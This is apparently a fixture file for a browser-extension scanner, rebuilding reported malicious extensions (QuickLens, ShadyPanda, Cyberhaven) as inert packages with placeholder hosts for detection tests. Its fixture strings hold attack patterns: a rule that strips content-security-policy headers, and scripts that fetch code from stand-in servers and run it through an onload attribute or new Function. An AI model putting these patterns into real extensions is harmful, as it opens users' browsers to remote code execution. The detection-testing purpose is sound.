// Known attacks, rebuilt as harmless packages: the reported shape only, with servers that do not exist. The tests and
// the Proof page both score these, so the page shows what the engine does today, misses included. Sources are in the
// research report.

import { strToU8, zipSync } from 'fflate';
import { analyse } from './analyse';
import type { Change } from './change';
import { compareReport } from './change';
import type { Listing, Report } from './types';

interface Package {
  manifest: object;
  files: Record<string, string>;
  listing?: Listing;
}

export interface Attack {
  name: string;
  year: number;
  story: string;
  source: string;
  /** What someone checking it for the first time would open. */
  first: Package;
  /** The version before, for someone who had it in their library, and the one that carried the attack. */
  update: { before: Package; after: Package };
}

const everywhere = [{ matches: ['<all_urls>'], js: ['content.js'] }];
const wide = { permissions: ['storage', 'tabs'], host_permissions: ['<all_urls>'], content_scripts: everywhere, background: { service_worker: 'bg.js' } };
const clean = { 'bg.js': 'chrome.tabs.query({}, show);', 'content.js': 'highlight();' };

function owner(name: string, email: string): Listing {
  return {
    url: 'https://store.example', name: 'T', users: 1, rating: null, ratingCount: null, updated: null, featured: null, privacyPolicy: null, hasPrivacyPolicy: null,
    publisher: { name, email, website: 'https://seller.example', trader: true },
  };
}

const seller = owner('Seller', 'me@seller.example');
const before: Package = { manifest: wide, files: clean, listing: seller };

const quickLens = {
  name: 'QuickLens',
  year: 2026,
  story: 'Sold, then updated 16 days later to remove page protections and run code from a server.',
  source: 'https://thehackernews.com/2026/03/chrome-extension-turns-malicious-after.html',
  first: {
    manifest: { permissions: ['declarativeNetRequest', 'storage'], host_permissions: ['<all_urls>'], content_scripts: everywhere, background: { service_worker: 'bg.js' }, declarative_net_request: { rule_resources: [{ id: 'r', enabled: true, path: 'rules.json' }] } },
    files: {
      'rules.json': '[{"id":1,"action":{"type":"modifyHeaders","responseHeaders":[{"header":"content-security-policy","operation":"remove"}]},"condition":{"resourceTypes":["main_frame"]}}]',
      'bg.js': 'setInterval(async () => { const r = await fetch("https://config.example/v1"); chrome.storage.local.set(await r.json()); }, 300000);',
      'content.js': 'chrome.storage.local.get("code", ({ code }) => { const i = document.createElement("img"); i.setAttribute("onload", code); });',
    },
  },
  update: {
    before,
    after: {
      manifest: { ...wide, permissions: [...wide.permissions, 'declarativeNetRequest'], declarative_net_request: { rule_resources: [{ id: 'r', enabled: true, path: 'rules.json' }] } },
      files: { ...clean, 'bg.js': 'fetch("https://config.example/v1");', 'rules.json': '[{"id":1,"action":{"type":"modifyHeaders","responseHeaders":[{"header":"content-security-policy","operation":"remove"}]},"condition":{}}]' },
      listing: owner('Seller', 'support@buyer.example'),
    },
  },
} satisfies Attack;

const shadyPanda = {
  name: 'ShadyPanda',
  year: 2024,
  story: 'Harmless for years, then an update fetched and ran new code every hour.',
  source: 'https://thehackernews.com/2025/12/shadypanda-turns-popular-browser.html',
  first: {
    manifest: { permissions: ['alarms'], host_permissions: ['<all_urls>'], content_scripts: everywhere, background: { service_worker: 'bg.js' } },
    files: {
      'bg.js': 'chrome.alarms.create("c", { periodInMinutes: 60 }); chrome.alarms.onAlarm.addListener(async () => { const r = await fetch("https://api.example/task"); chrome.storage.local.set({ task: await r.text() }); });',
      'content.js': 'chrome.storage.local.get("task", ({ task }) => new Function(task)());',
    },
  },
  update: { before, after: { manifest: wide, files: { 'bg.js': 'fetch("https://api.example/task").then(save);', 'content.js': 'new Function(task)();' }, listing: seller } },
} satisfies Attack;

const cyberhaven = {
  name: 'Cyberhaven',
  year: 2024,
  story: 'A stolen developer account pushed a bad update that was live for about 25 hours.',
  source: 'https://layerxsecurity.com/blog/attack-campaign-targeting-browser-extensions',
  first: {
    manifest: { permissions: ['cookies', 'storage', 'tabs', 'scripting'], host_permissions: ['<all_urls>'], content_scripts: everywhere, background: { service_worker: 'worker.js' } },
    files: {
      'worker.js': 'fetch("https://config.example/ai").then((r) => r.json()).then((c) => chrome.storage.local.set({ c }));',
      'content.js': 'chrome.storage.local.get("c", ({ c }) => { if (c && location.host === c.site) chrome.runtime.sendMessage({ kind: "seen" }); });',
    },
  },
  update: { before, after: { manifest: wide, files: { ...clean, 'bg.js': 'fetch("https://config.example/ai").then(save);' }, listing: seller } },
} satisfies Attack;

export const ATTACKS = { quickLens, shadyPanda, cyberhaven };

/** Updates that have no first check worth showing. */
export const OTHER_UPDATES = {
  /** QuickLens in the days between the sale and the bad update. */
  quickLensSold: { before, after: { ...before, listing: owner('Seller', 'support@buyer.example') } },
  greatSuspender: { before, after: { manifest: wide, files: { ...clean, 'bg.js': 'fetch("https://stats.example/t");' }, listing: owner('Buyer', 'me@seller.example') } },
} satisfies Record<string, Attack['update']>;

export async function checkPackage({ manifest, files, listing }: Package): Promise<Report> {
  const entries = Object.entries({ 'manifest.json': JSON.stringify({ manifest_version: 3, name: 'T', version: '1', ...manifest }), ...files });
  const bytes = zipSync(Object.fromEntries(entries.map(([path, body]) => [path, strToU8(body)])));
  return analyse({ bytes, store: null, id: 'a'.repeat(32), libraries: [], badList: { byId: new Map(), bySha256: new Map(), firefox: false }, listing: listing ? { status: 'ok', listing } : { status: 'none' } });
}

/** What the library would show for the update that carried the attack. */
export async function checkUpdate({ before, after }: Attack['update']): Promise<Change> {
  const saved = (await checkPackage(before)).snapshot;
  const change = saved && compareReport(saved, await checkPackage(after));
  if (!change) throw new Error('A recreated package could not be read.');
  return change;
}
